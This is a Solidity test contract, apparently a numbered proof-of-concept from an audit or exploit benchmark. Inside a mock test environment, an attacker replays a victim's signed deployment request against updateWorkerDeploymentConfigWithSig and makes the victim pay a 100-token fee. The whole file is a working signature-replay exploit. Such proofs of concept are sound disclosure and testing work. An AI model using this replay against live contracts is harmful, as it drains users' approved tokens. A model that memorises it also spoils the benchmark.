// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L09_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xB0B;
    address victim;
    address attacker;
    string constant SERVER_URL = "app.crestal.network";
    string constant BASE64_PROPOSAL = "base64proposal";
    uint256 constant COST = 100e18;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _adminSetup();
        _victimSetup();

        bytes memory sig = _signDeployment();
        bytes32 requestID = _createDeployment(sig);

        uint256 balBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken),
                projectId,
                requestID,
                BASE64_PROPOSAL,
                sig
            )
        );
        assertTrue(ok, "replay failed");

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfter, COST, "victim did not lose update fee");
    }

    function _adminSetup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _victimSetup() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signDeployment() private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, BASE64_PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _createDeployment(bytes memory sig) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithTokenWithSig(
            projectId,
            BASE64_PROPOSAL,
            workerAddress,
            SERVER_URL,
            address(mockToken),
            sig
        );
    }
}
